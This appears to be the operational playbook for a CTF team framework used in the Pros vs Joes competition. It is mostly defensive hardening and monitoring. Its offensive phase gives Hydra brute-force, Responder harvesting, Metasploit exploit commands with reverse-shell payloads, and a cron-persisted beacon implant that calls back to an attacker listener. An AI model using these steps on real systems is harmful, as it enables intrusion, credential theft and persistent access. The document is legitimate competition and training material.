# KuangMark11 — Pros vs Joes CTF Playbook

Complete operational guide for using the KuangMark11 framework in the
Pros vs Joes competition. Work top-to-bottom before the match starts;
jump to the relevant phase during the game.

> **Hard rules to remember:**
> 1. **NO FIREWALLS.** PvJ disallows them. Never add netfilter/nftables/ufw rules.
> 2. **Never break a scored service.** Availability is graded (DNS is scored).
> 3. **Never lock yourself out.** Install your key *before* any hardening step.
> 4. **Snapshot before you change.** You can't detect drift without a baseline.

---

## Phase 0 — Pre-game Setup (1-2 hours before the match)

### 0.1 Install KuangMark11

```bash
# Clone the repo (or pull pre-staged copy)
git clone <team-repo-url> KuangMark11
cd KuangMark11

# Install with all extras (paramiko for SSH, numpy for RAG, msgpack for exploit)
pip install -e '.[all,dev]'

# Or use hatch (manages its own venv)
pipx install hatch
hatch env create
```

### 0.2 Generate your team's signing key

This key is baked into the hardened kernel — unsigned modules can't load.
**Keep it secret. Do this ONCE and commit it to the team repo.**

The signing scripts live inside the KuangMark11 repo at `vendor/ctf-blue-team/`:

```bash
cd vendor/ctf-blue-team/kernel/module-signing
./generate-keys.sh
# Output: ctf_signing_key.pem + ctf_signing_cert.der
```

### 0.3 Build hardened kernels (or use pre-compiled)

**Option A — Pre-compiled (fastest, recommended):**

If someone already built the kernels, commit the tarballs to `prebuilt-kernels/`:

```bash
mkdir -p prebuilt-kernels/
# Copy pre-compiled tarballs here:
#   ctf-kernel-6.6.30-ctfhardened.tar.zst
#   ctf-kernel-6.1.90-ctfhardened.tar.zst
#   ctf-kernel-5.15.160-ctfhardened.tar.zst
```

**Option B — Build from Docker (requires Docker + ~30min per kernel):**

```bash
# Build all three versions (from the KuangMark11 root)
cd vendor/ctf-blue-team/kernel/portable
./build-portable.sh 6.6.30
./build-portable.sh 6.1.90
./build-portable.sh 5.15.160
# Output lands in vendor/ctf-blue-team/kernel/portable/out/
```

**Option C — Let KuangMark11 handle it (build only, does NOT deploy):**

```bash
km11 -c "run stagectf"
```

`stagectf` **builds/stages** kernel tarballs locally — it does NOT push them
to any host. Deployment happens later when `linuxharden` runs against a
target (step 2.2).

What it does:
1. Reads versions from `[kernel] versions` in `kuangmark11.conf`
   (default: `6.6.30, 6.1.90, 5.15.160` — override to build fewer/different)
2. Checks `vendor/ctf-blue-team/kernel/portable/out/` for existing tarballs
3. Copies valid prebuilts from `prebuilt-kernels/` if found
4. Falls back to Docker build (`build-portable.sh`) if no prebuilt exists
5. Skips with a warning if neither prebuilt nor Docker is available

To control which versions get built, set them in the config:

```ini
[kernel]
versions = 6.6.30,6.1.90
```

### 0.4 Verify kernel tarballs

```bash
km11 -c "run stagectf verify=True"
# Shows each tarball: version, vmlinuz path, module count, validity
```

### 0.5 Configure KuangMark11

Edit `kuangmark11.conf` (or let stagectf create a default):

```ini
[operation]
name = PvJ-2026
event = Pros vs Joes 2026 DEFCON
team = A1_Eat_My_RAM

[network]
ranges = 10.0.X.0/24             # YOUR team's subnet
team_subnet = 10.0.X.0/24
scored_ports = 53,80,443,25       # ports the scorebot grades

[access]
team_pubkey = ssh-ed25519 AAAA... team@pvj
initial_key_file = ~/.ssh/pvj_team_key
initial_user = root               # default SSH user for all discovered boxes
initial_password = CompetitionPW  # default password given at game start
alt_port = 2222                   # resilient access alt-sshd port

[kernel]
versions = 6.6.30,6.1.90,5.15.160
toolkit_tarball = ./ctf-blue-team.tar.gz
toolkit_dir = ./vendor/ctf-blue-team
prebuilt_dir = ./prebuilt-kernels

[exploit]
msf_rpc_host = 127.0.0.1         # local msfrpcd
msf_rpc_port = 55553

[beacon]
callback_host = 10.0.X.Y         # YOUR analyst machine IP
callback_port = 4444

[flags]
submit_url = http://scorebot:8080/submit   # scorebot API
search_paths = /root/flag.txt,/home/*/flag.txt,/opt/flag.txt,/var/flag.txt

[hooks]
linux = linuxharden               # auto-harden Linux boxes on discovery
windows =                          # Windows crew handles theirs
```

### 0.6 Set up local AI (optional but recommended)

```bash
# Install Ollama and pull the embedding model
ollama serve &
ollama pull nomic-embed-text
ollama pull qwen2.5-coder:7b

# Stage knowledge bases
mkdir -p docs/dns docs/linux docs/windows docs/pfsense
# Copy relevant docs into each KB dir

# Run the full pregame playbook
km11 -c "playbook pregame"
# This runs stagectf which:
#   - Checks/creates config
#   - Validates or builds kernels
#   - Stages SOP.md into docs/linux/
#   - Checks Ollama + embed model
#   - Builds RAG indexes if Ollama is running
```

### 0.7 Pack the toolkit tarball

```bash
tar czf ctf-blue-team.tar.gz -C vendor ctf-blue-team/
# This tarball gets uploaded to every box during hardening
```

### 0.8 Start the framework

```bash
# Interactive console
km11
# OR with a specific config
km11 --conf kuangmark11.conf

# You'll see:
# KuangMark11 console — type 'help'. Ctrl-D to quit.
# km11>
```

### 0.9 Set initial credentials

PvJ hands you a default user/password for all your servers. Set it once and
every cartridge will use it automatically when connecting to discovered devices.

**Option A — In the config file (recommended):**

```ini
[access]
initial_user = root
initial_password = CompetitionPW
initial_key_file = ~/.ssh/pvj_team_key   # optional, used if available
```

**Option B — At runtime via the console:**

```
km11> creds default root CompetitionPW
```

**How credential resolution works:**

When any cartridge needs to SSH into a device, it resolves credentials in order:

1. **Explicit arguments** — `run linuxharden target=10.0.0.5 password=override`
2. **Per-device stored credentials** — set via `creds add` or auto-stored by Hydra
3. **Default credentials** — `initial_user` / `initial_password` / `initial_key_file`
   from config

This means:
- Newly discovered boxes use the default credentials automatically
- When you change a box's password, store the new one with `creds add`
- That box will use its stored credential; all others keep using the default

**Per-device credential management:**

```bash
# Store credentials for a specific box (overrides the default for this box)
km11> creds add 10.0.0.5 root NewPassword123

# List all stored credentials (shows default + per-device)
km11> creds list

# Remove stored credentials (box falls back to default)
km11> creds remove 10.0.0.5 root
```

**Auto-stored credentials:** When `credattack` cracks a password via Hydra,
the result is automatically stored on the target device. Other cartridges
(beacon, flagharvest) can then reuse it without re-specifying.

---

## Phase 1 — Game Start: Discovery (first 5 minutes)

### 1.1 Start network discovery

```
km11> playbook discover
```

This starts the `scan` cartridge in the background. It continuously:
- Pings all IPs in your configured `ranges`
- TCP-probes the `DEFAULT_PORTS` (22, 53, 80, 443, 25, 110, 143, 3389, 445, ...)
- Auto-detects OS (Linux vs Windows based on open ports)
- Marks devices online/offline based on `offline_after` timeout
- **Fires the `[hooks]` cartridge** on first discovery:
  - Linux boxes auto-fire `linuxharden`
  - Windows boxes are flagged for the Windows crew

### 1.2 Monitor discovery in real-time

```
km11> watch 3
```

Live-refreshing table every 3 seconds:
```
IP               OS       state    hardened owner        services
----------------------------------------------------------------------------------
10.0.0.5         linux    online   no       -            22/tcp, 53/tcp*, 80/tcp*
10.0.0.10        windows  online   no       -            3389/tcp, 445/tcp
10.0.0.15        linux    online   yes      alice        22/tcp, 25/tcp*
```
(Press Ctrl-C to stop watching.)

### 1.3 Check overall status

```
km11> status
```

---

## Phase 2 — First Contact: Lockdown (first 15 minutes)

For each discovered Linux box, KuangMark11 automatically runs the
`first_contact` playbook if hooks are configured. You can also run it manually:

### 2.1 Automatic (via hooks)

When `scan` discovers a Linux box, it fires `linuxharden` automatically.
The `linuxharden` cartridge does everything in order:

1. **Installs your team SSH key** (never get locked out)
2. **Uploads the toolkit tarball** and unpacks to `/opt/ctf/`
3. **Saves a hash baseline** (`make-baseline.sh save`) before any changes
4. **Runs `backdoor-scan.sh`** and preserves output in device notes
5. **Runs `lockdown.sh`** (claims access, purges LD_PRELOAD, strips foreign keys,
   immutable filesystem)
6. **Runs `harden.sh --no-firewall`** (sysctl hardening, account lockdown, NO firewall)
7. **Installs self-heal watchdog** (resilient access, alt-sshd on port 2222)
8. **Pushes the hardened kernel** (if tarball is in the toolkit)
   - Falls back to **modsign** (sign all modules + enforce) if no kernel tarball
9. **Reboots** into the hardened kernel

### 2.2 Manual per-box lockdown

```
km11> run linuxharden target=10.0.0.5
# Picks the newest kernel version from the toolkit.

# To push a specific kernel version:
km11> run linuxharden target=10.0.0.5 kernel_version=6.6.30
```

The toolkit may contain multiple kernel tarballs (e.g. 6.6.30, 6.1.90,
5.15.160). Without `kernel_version`, linuxharden picks the newest. Use
`kernel_version` to target a specific one (e.g. if a distro needs an
older kernel).

Or for the full playbook (triage first, then harden, then deploy canary tokens):

```
km11> playbook first_contact 10.0.0.5
```

This runs in order:
1. `triage` — read-only evidence collection (processes, listeners, keys, cron,
   SUID, modules, etc.) saved to a timestamped bundle
2. `linuxharden` — full lockdown sequence as above
3. `deception` — deploys 3 canary tokens (honeyfiles, fake creds, DNS/HTTP tokens)

### 2.3 Post-reboot verification

After a box reboots, verify it came back healthy:

```
km11> run linuxharden target=10.0.0.5 verify=True
```

This checks:
- SSH reachable (with retry/backoff for slow boots)
- Kernel is `-ctfhardened` (`uname -r`)
- All scored services are listening
- Global `scored_ports` from config are checked too

### 2.4 Module signing fallback

If no hardened kernel tarball exists (no Docker, no prebuilt):

```
km11> run modsign target=10.0.0.5 mode=full
```

This:
1. Uploads `enforce-signing.sh` + your signing key
2. Signs every `.ko` module under `/lib/modules/$(uname -r)`
3. Adds `module.sig_enforce=1 lockdown=confidentiality` to boot params
4. Requires a reboot to take effect

### 2.5 Windows boxes

Windows hardening is handled by the Windows crew. KuangMark11 flags them:

```
km11> run windowsharden target=10.0.0.10
# "delegated to Windows crew"
```

---

## Phase 3 — Continuous Defense (ongoing)

### 3.1 Start full defensive monitoring

```
km11> playbook defend
```

This starts:
- **`scan`** — continuous network discovery (catches new/revived devices)
- **`monitor`** — periodic snapshots + diff on every device, alerting on:
  - New listening ports
  - New outbound connections to unexpected hosts
  - Changed authorized_keys
  - New cron/systemd persistence
  - Appearance of `/etc/ld.so.preload`
  - Unbacked kernel modules

### 3.2 Monitor alerts

```
km11> watch 5
```

The monitor cartridge logs alerts at WARNING level. Watch the console output for:
```
WARNING linuxharden verify: scored 53/tcp DOWN on 10.0.0.5
WARNING monitor: [critical] preload changed on 10.0.0.5
WARNING monitor: [high] authkeys changed on 10.0.0.15
```

### 3.3 Re-run triage on compromised boxes

When monitor alerts on a box, collect fresh evidence before acting:

```
km11> run triage target=10.0.0.5
```

Then re-harden:

```
km11> run linuxharden target=10.0.0.5
```

On re-runs, linuxharden runs `make-baseline.sh diff` instead of `save`,
showing you exactly what changed since last hardening.

### 3.4 Re-verify all boxes

After a round of hardening, verify all scored services are still up:

```
km11> run linuxharden target=10.0.0.5 verify=True
km11> run linuxharden target=10.0.0.15 verify=True
```

### 3.5 Generate reports

```
km11> report md km11-report.md     # Markdown report
km11> report html km11-report.html # HTML report with tables
```

Reports include: device inventory, service status, vulnerability summary,
hardening status, analyst ownership, run log.

### 3.6 Save and restore state

```
km11> save                          # saves to kuangmark11.state.json
km11> save /path/to/backup.json    # explicit path
km11> load-state backup.json       # restore from a backup
```

State auto-saves on changes (debounced). Share the state file with teammates.

### 3.7 Ask the AI

```
km11> ask how do I block AXFR on BIND?
km11> ask what are the first 15 minute steps?
km11> ask how to detect LD_PRELOAD hooks?
```

RAG-grounded answers from your staged knowledge bases + SOP.

---

## Phase 4 — Scorched Earth: Offensive Operations

**This phase is CTF-authorized.** These tools target opponent infrastructure
only. Never use them against your own boxes or outside the CTF environment.

### 4.1 Credential Attacks

**Check available tools:**

```
km11> run credattack mode=check
```

**Hydra brute-force against opponent SSH:**

```
km11> run credattack target=10.1.0.5 mode=hydra service=ssh pass_list=/opt/wordlists/rockyou-mini.txt
```

**Hydra against other services:**

```
km11> run credattack target=10.1.0.5 mode=hydra service=ftp pass_list=passwords.txt
km11> run credattack target=10.1.0.5 mode=hydra service=mysql user=root pass_list=passwords.txt
```

**Responder (credential harvesting on the network):**

```
km11> run credattack mode=responder interface=eth0 timeout=300
```

Captures NTLMv2 hashes, HTTP credentials, etc. from opponent traffic.

### 4.2 Exploitation via Metasploit

**Prerequisites:** Start msfrpcd locally:
```bash
msfrpcd -P msf -S -f -a 127.0.0.1 -p 55553
```

**Launch an exploit:**

```
km11> run exploit target=10.1.0.5 module=exploit/unix/ftp/vsftpd_234_backdoor payload=cmd/unix/interact
```

**Check active sessions:**

```python
# In the console, load and query:
km11> load exploit
# Then use the Python API:
# cart = mgr.load("exploit")
# cart.sessions()
```

**Common modules for CTF:**

```
km11> run exploit target=10.1.0.5 module=exploit/unix/ftp/vsftpd_234_backdoor payload=cmd/unix/interact
km11> run exploit target=10.1.0.5 module=exploit/multi/samba/usermap_script payload=cmd/unix/reverse
km11> run exploit target=10.1.0.5 module=exploit/linux/http/apache_mod_cgi_bash_env_exec payload=linux/x86/shell_reverse_tcp
```

### 4.3 Beacon Deployment (Post-Exploitation Persistence)

Once you have access to an opponent box, deploy a persistent callback:

**Reverse shell (calls back to your machine):**

```
km11> run beacon target=10.1.0.5 type=reverse_shell callback_host=10.0.X.Y callback_port=4444
```

**Bind shell (listens on the target):**

```
km11> run beacon target=10.1.0.5 type=bind_shell callback_port=5555
```

The beacon:
- Drops a script to `/opt/.km11/beacon.sh`
- Installs a cron job for persistence (every minute)
- Launches immediately in the background
- Uses multiple fallback methods (bash /dev/tcp, python socket)

**Listen for reverse shell callbacks:**
```bash
nc -lvp 4444
# or
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash
```

### 4.4 Flag Harvesting

**Search and collect flags from an opponent box:**

```
km11> run flagharvest target=10.1.0.5
```

This:
1. SSHes into the target
2. Searches all paths in `[flags] search_paths` config
3. Displays found flags
4. Optionally submits to the scorebot API (if `submit_url` is configured)

**With explicit submission:**

```
km11> run flagharvest target=10.1.0.5 submit_url=http://scorebot:8080/submit
```

### 4.5 Full Offensive Workflow

For each opponent box you've compromised:

```bash
# 1. Crack credentials (auto-stored on the device entity)
km11> run credattack target=10.1.0.5 mode=hydra service=ssh pass_list=passwords.txt
# Output: cracked: [{login: root, password: toor}], stored: 1

# 2. Harvest flags — uses the cracked password automatically
km11> run flagharvest target=10.1.0.5

# 3. Deploy persistent access — also uses stored creds
km11> run beacon target=10.1.0.5 type=reverse_shell callback_host=10.0.X.Y

# 4. Exploit additional services for more flags
km11> run exploit target=10.1.0.5 module=exploit/unix/ftp/vsftpd_234_backdoor payload=cmd/unix/interact

# 5. Re-harvest after gaining deeper access
km11> run flagharvest target=10.1.0.5
```

Hydra-cracked credentials are **automatically stored** on the device. Subsequent
cartridges (beacon, flagharvest) find them via `resolve_creds` — no need to
re-type the password.

---

## Quick Reference: All Console Commands

| Command | Description |
|---------|-------------|
| `help` | Show command list |
| `status` | Cartridge + operation status |
| `cartridges` | List all available cartridges |
| `load <name>` | Load a cartridge |
| `run <name> [k=v ...]` | Run a cartridge with arguments |
| `stop <name>` | Stop a long-running cartridge |
| `unload <name>` | Unload a cartridge |
| `playbooks` | List available playbooks |
| `playbook <name> [ips...]` | Run a playbook |
| `report [md\|html] [path]` | Generate a report |
| `save [path]` | Save operation state |
| `load-state [path]` | Restore operation state |
| `watch [interval]` | Live device table (Ctrl-C to stop) |
| `ask <question>` | Query the local LLM |
| `creds list` | Show default + per-device stored credentials |
| `creds default <user> <pass>` | Set initial credentials for all discovered boxes |
| `creds add <ip> <user> <pass>` | Store per-device credentials (overrides default) |
| `creds remove <ip> <user>` | Remove per-device credentials (falls back to default) |
| `quit` | Exit (auto-saves state) |

## Quick Reference: All Cartridges

| Cartridge | Type | Description |
|-----------|------|-------------|
| `stagectf` | one-shot | Pre-game readiness: config, kernels, RAGs, LLM check |
| `scan` | long-running | Continuous network discovery + OS detection |
| `triage` | one-shot | Read-only evidence collection from a target |
| `linuxharden` | one-shot | Full Linux lockdown: key, baseline, scan, harden, kernel, reboot |
| `modsign` | one-shot | Module signing enforcement on existing distro kernels |
| `deception` | one-shot | Deploy canary tokens on our boxes (detection only) |
| `monitor` | long-running | Continuous drift/beacon detection on our boxes |
| `windowsharden` | one-shot | Stub — delegated to Windows crew |
| `exploit` | one-shot | Metasploit RPC wrapper (offensive) |
| `beacon` | one-shot | Implant dropper — reverse/bind shell (offensive) |
| `flagharvest` | one-shot | Flag collection + scorebot submission (offensive) |
| `credattack` | one-shot | Hydra brute-force + Responder harvesting (offensive) |

## Quick Reference: Playbooks

| Playbook | Steps | Description |
|----------|-------|-------------|
| `pregame` | stagectf | Verify toolkit is staged and ready |
| `discover` | scan | Start perpetual network discovery |
| `first_contact` | triage, linuxharden, deception (per target) | New box: evidence, harden, deploy canaries |
| `defend` | scan, monitor | Full defensive posture |

---

## Troubleshooting

**"toolkit tarball missing"** — Run `playbook pregame` or create the tarball
manually with `tar czf ctf-blue-team.tar.gz -C vendor ctf-blue-team/`.

**"linuxharden needs paramiko"** — Install SSH extra: `pip install 'kuangmark11[ssh]'`.

**"modsign fallback failed: enforce-signing.sh not found"** — The toolkit_dir
doesn't contain the module-signing scripts. Check `[kernel] toolkit_dir` in config.

**Scored service DOWN after hardening** — Run `run linuxharden target=<ip> verify=True`
to check. The self-heal watchdog (`ctf-restore.timer`) runs every 60s and
restores access + restarts sshd automatically.

**Can't reach a box after reboot** — The alt-sshd listens on port 2222:
`ssh -p 2222 root@<ip>`. The watchdog also restores the main sshd.

**msfrpcd unreachable** — Start it: `msfrpcd -P msf -S -f -a 127.0.0.1 -p 55553`.
The exploit cartridge degrades cleanly (returns `available: false`).

**hydra/responder not found** — Install them on your analyst machine. The
credattack cartridge detects their absence and reports `available: false`.
